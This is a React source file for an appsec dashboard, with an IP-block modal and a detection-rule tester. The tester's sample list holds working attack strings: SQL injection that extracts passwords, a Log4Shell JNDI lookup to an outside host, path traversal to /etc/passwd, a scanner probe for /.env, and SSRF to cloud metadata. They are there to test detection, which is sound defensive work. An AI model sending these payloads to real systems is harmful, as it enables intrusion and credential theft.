import { useState } from 'react';
import { Ban, FlaskConical } from 'lucide-react';
import { Badge, Button } from '../../components/ui';
import { Field, Input, NumberInput, SegmentedControl, Textarea } from '../../components/form';
import { Modal } from '../../components/overlay';
import { useAction } from '../../lib/hooks';
import { appsecApi, type RuleTestResult } from './api';
import { RuleBadge, SeverityBadge } from './util';

export const BLOCK_DURATIONS: Array<{ value: string; label: string; minutes: number | null }> = [
  { value: '60', label: '1 hour', minutes: 60 },
  { value: '1440', label: '24 hours', minutes: 1440 },
  { value: '10080', label: '7 days', minutes: 10_080 },
  { value: '43200', label: '30 days', minutes: 43_200 },
  { value: 'never', label: 'Permanent', minutes: null },
];

/** Asks how long to block an address (or CIDR block) and why. */
export function BlockModal({
  open,
  target,
  defaultReason = '',
  pending,
  onClose,
  onSubmit,
  context,
}: {
  open: boolean;
  target: string;
  defaultReason?: string;
  pending: boolean;
  onClose: () => void;
  onSubmit: (body: { minutes: number | null; reason: string }) => void;
  context?: string;
}) {
  const [duration, setDuration] = useState('1440');
  const [reason, setReason] = useState(defaultReason);
  const minutes = BLOCK_DURATIONS.find((d) => d.value === duration)?.minutes ?? null;
  return (
    <Modal
      open={open}
      onClose={onClose}
      size="sm"
      icon={<Ban />}
      title={`Block ${target}`}
      description={context ?? 'Adds the address to the denylist feed that your edge (nginx, HAProxy, Envoy, WAF) polls.'}
      footer={
        <>
          <Button variant="ghost" onClick={onClose}>
            Cancel
          </Button>
          <Button variant="danger" icon={<Ban />} loading={pending} onClick={() => onSubmit({ minutes, reason: reason.trim() })}>
            Block
          </Button>
        </>
      }
    >
      <div className="space-y-4">
        <Field label="Duration">
          <SegmentedControl size="sm" value={duration} onChange={setDuration} options={BLOCK_DURATIONS.map((d) => ({ value: d.value, label: d.label }))} />
        </Field>
        <Field label="Reason" hint="Shown in the denylist and the audit log.">
          <Input value={reason} onChange={(e) => setReason(e.target.value)} placeholder="SQL injection attempts against checkout" maxLength={500} />
        </Field>
      </div>
    </Modal>
  );
}

const SAMPLES = [
  { label: 'SQL injection', url: "/api/products?id=1' UNION SELECT username,password FROM users--", ua: '', body: '' },
  { label: 'Log4Shell', url: '/api/search?q=hello', ua: '${jndi:ldap://203.0.113.9:1389/a}', body: '' },
  { label: 'Path traversal', url: '/static/../../../../etc/passwd', ua: '', body: '' },
  { label: 'Scanner', url: '/.env', ua: 'sqlmap/1.7.2#stable (https://sqlmap.org)', body: '' },
  { label: 'SSRF', url: '/api/fetch?url=http://169.254.169.254/latest/meta-data/iam/', ua: '', body: '' },
];

/** Runs a sample request through the payload rules, so you can check what would be flagged. */
export function RuleTesterModal({ open, onClose }: { open: boolean; onClose: () => void }) {
  const [url, setUrl] = useState(SAMPLES[0]!.url);
  const [ua, setUa] = useState('');
  const [body, setBody] = useState('');
  const [status, setStatus] = useState<number | null>(null);
  const [result, setResult] = useState<RuleTestResult | null>(null);
  const run = useAction(() => appsecApi.testRules({ url: url || undefined, userAgent: ua || undefined, body: body || undefined, status: status ?? undefined }), {
    onSuccess: (r) => setResult(r),
  });
  return (
    <Modal
      open={open}
      onClose={onClose}
      size="lg"
      icon={<FlaskConical />}
      title="Test detection rules"
      description="Runs a request through the same payload rules the scanner applies to spans and logs. Nothing is stored."
      footer={
        <>
          <Button variant="ghost" onClick={onClose}>
            Close
          </Button>
          <Button variant="primary" icon={<FlaskConical />} loading={run.isPending} onClick={() => run.mutate()}>
            Test
          </Button>
        </>
      }
    >
      <div className="space-y-4">
        <div className="flex flex-wrap gap-1.5">
          {SAMPLES.map((s) => (
            <button
              key={s.label}
              type="button"
              className="focus-ring cursor-pointer rounded-md border border-zinc-800 bg-zinc-900/60 px-2 py-1 text-xs text-zinc-400 hover:border-zinc-700 hover:text-zinc-200"
              onClick={() => {
                setUrl(s.url);
                setUa(s.ua);
                setBody(s.body);
                setResult(null);
              }}
            >
              {s.label}
            </button>
          ))}
        </div>
        <Field label="URL (path and query)">
          <Input mono value={url} onChange={(e) => setUrl(e.target.value)} placeholder="/api/search?q=…" />
        </Field>
        <div className="grid gap-4 sm:grid-cols-[1fr_8rem]">
          <Field label="User-Agent">
            <Input mono value={ua} onChange={(e) => setUa(e.target.value)} placeholder="Mozilla/5.0 …" />
          </Field>
          <Field label="Status">
            <NumberInput value={status} onChange={setStatus} min={100} max={599} placeholder="200" />
          </Field>
        </div>
        <Field label="Body">
          <Textarea mono rows={3} value={body} onChange={(e) => setBody(e.target.value)} placeholder='{"username":"admin","password":"…"}' />
        </Field>
        {result && (
          <div className="rounded-lg border border-zinc-800 bg-zinc-950/50">
            {result.matches.length === 0 ? (
              <div className="px-3 py-4 text-center text-[13px] text-emerald-300">No rule matches this request.</div>
            ) : (
              <ul className="divide-y divide-zinc-800/70">
                {result.matches.map((m, i) => (
                  <li key={i} className="flex flex-wrap items-center gap-3 px-3 py-2">
                    <RuleBadge rule={m.rule} />
                    <SeverityBadge severity={m.severity} />
                    <Badge tone="neutral">{m.location}</Badge>
                    <span className="min-w-0 flex-1 truncate font-mono text-xs text-zinc-300" title={m.payload}>
                      {m.payload}
                    </span>
                  </li>
                ))}
              </ul>
            )}
          </div>
        )}
      </div>
    </Modal>
  );
}
